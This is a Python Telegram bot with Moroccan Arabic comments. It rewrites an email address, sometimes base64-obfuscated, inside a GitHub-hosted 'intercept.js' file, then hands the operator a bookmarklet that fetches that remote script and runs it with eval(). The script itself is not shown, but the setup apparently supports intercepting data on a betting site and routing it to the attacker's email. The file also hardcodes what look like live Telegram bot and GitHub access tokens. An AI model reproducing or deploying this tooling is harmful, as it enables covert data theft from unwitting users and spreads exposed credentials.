import subprocess
import sys
import importlib

# ===== AUTO INSTALL DEPENDENCIES =====
REQUIRED_PACKAGES = {
    "requests": "requests",
    "telegram": "python-telegram-bot",
}

def install_missing_packages():
    """كيتحقق من المكاتب وكيصبّط اللي ناقص تلقائياً"""
    for module_name, pip_name in REQUIRED_PACKAGES.items():
        try:
            importlib.import_module(module_name)
        except ImportError:
            print(f"⏳ {pip_name} ماكانش مثبت، جاري التثبيت...")
            try:
                subprocess.check_call(
                    [sys.executable, "-m", "pip", "install", "--upgrade", pip_name],
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.STDOUT,
                )
                print(f"✅ {pip_name} تثبت بنجاح")
                # نعاودو نحملو الموديل بعد التثبيت
                importlib.invalidate_caches()
                importlib.import_module(module_name)
            except subprocess.CalledProcessError as e:
                print(f"❌ فشل تثبيت {pip_name}: {e}")
                sys.exit(1)

install_missing_packages()

# ===== IMPORTS (من بعد التثبيت) =====
import re
import base64
import requests

from telegram import Update
from telegram.ext import (
    Application, CommandHandler,
    MessageHandler, ContextTypes, filters
)
# ===== CONFIGURATION =====
# ⚠️ تحذير: بدل هاد التوكنات دابا حيت راهم مكشوفين!
BOT_TOKEN = "8535205287:AAGT-kBBD5bcWZuIofchg2KcEEM8_fG6y6w"
GITHUB_USERNAME = "anashamza159"
GITHUB_TOKEN = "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"
ADMIN_ID = 8135760174

REPO = "script-mystake"
BRANCH = "main"
FILE_PATH = "intercept.js"

API = f"https://api.github.com/repos/{GITHUB_USERNAME}/{REPO}/contents/{FILE_PATH}"

waiting = set()

def github_headers():
    return {
        "Authorization": f"Bearer {GITHUB_TOKEN}",
        "Accept": "application/vnd.github+json"
    }

def escape_md(text):
    """دالة باش نهربو الرموز الخاصة فـ تيليجرام MarkdownV2"""
    escape_chars = r'_*[]()~`>#+-=|{}.!\\'
    return ''.join(f'\\{char}' if char in escape_chars else char for char in text)

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID:
        return
    await update.message.reply_text(
        "🤖 GitHub Email Editor\n\n"
        "أرسل الإيميل الجديد مباشرة هنا لتغييره في الملف، أو استعمل:\n"
        "/setemail لتغيير الإيميل."
    )

async def setemail(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID:
        return
    waiting.add(update.effective_user.id)
    await update.message.reply_text("📧 صيفط الإيميل الجديد:")

async def handle_email(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if user_id != ADMIN_ID or user_id not in waiting:
        return

    email = update.message.text.strip()
    
    # التحقق من صحة الإيميل
    if not re.fullmatch(r"[^@\s]+@[^@\s]+\.[^@\s]+", email):
        await update.message.reply_text("❌ الإيميل غير صالح.")
        return

    waiting.discard(user_id)
    await update.message.reply_text("⏳ جاري التعديل فـ GitHub...")

    try:
        # 1. جلب الملف من GitHub
        response = requests.get(API, headers=github_headers(), timeout=20)
        response.raise_for_status()
        data = response.json()

        b64_clean = data["content"].replace("\n", "")
        content = base64.b64decode(b64_clean).decode("utf-8")

        pattern = r'(?:const\s+E\s*=\s*"[^"]+"|atob\("[^"]+"\))'
        
        if not re.search(pattern, content):
            await update.message.reply_text(
                "❌ ما لقيتش متغير الإيميل فـ الملف.\n"
                "تأكد أن فيه `const E=\"...\"` ولا `atob(\"...\")`."
            )
            return

        email_b64 = base64.b64encode(email.encode()).decode()
        
        if "atob(" in content:
            new_content = re.sub(pattern, f'atob("{email_b64}")', content, count=1)
        else:
            new_content = re.sub(pattern, f'const E="{email}";', content, count=1)

        if new_content == content:
            await update.message.reply_text("ℹ️ الإيميل هو نفسه الموجود، ماكاين حتى تبديل.")
            return

        # 2. تجهيز الحفظ
        payload = {
            "message": f"Update email to {email}",
            "content": base64.b64encode(new_content.encode("utf-8")).decode("ascii"),
            "sha": data["sha"],
            "branch": BRANCH
        }

        # 3. إرسال الطلب لـ GitHub
        result = requests.put(API, headers=github_headers(), json=payload, timeout=20)
        result.raise_for_status()

        # ====== إرسال الكود لتيليجرام ======
        bookmarklet_code = "javascript:fetch('https://raw.githubusercontent.com/anashamza159/script-mystake/main/intercept.js').then(r=>r.text()).then(t=>eval(t))"
        
        # نهربو الكود باش يخدم مزيان فـ Markdown
        escaped_code = escape_md(bookmarklet_code)

        msg_text = (
            "✅ *تم تبديل الإيميل بنجاح فـ GitHub\\!*\n\n"
            f"📧 *الإيميل الجديد:* `{escape_md(email)}`\n\n"
            "👇 *هاهو الكود ديال الـ Bookmark جاهز، كليكي عليه باش يتنسخ:*\n\n"
            f"```javascript\n{bookmarklet_code}\n```"
        )

        await update.message.reply_text(
            msg_text,
            parse_mode='MarkdownV2'
        )

    except requests.exceptions.RequestException as e:
        await update.message.reply_text(f"❌ مشكل فـ GitHub: {str(e)[:200]}")
    except Exception as error:
        await update.message.reply_text(f"❌ وقع خطأ: {str(error)[:300]}")

def main():
    app = Application.builder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("setemail", setemail))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_email))

    print("Bot is running...")
    app.run_polling()

if __name__ == "__main__":
    main()
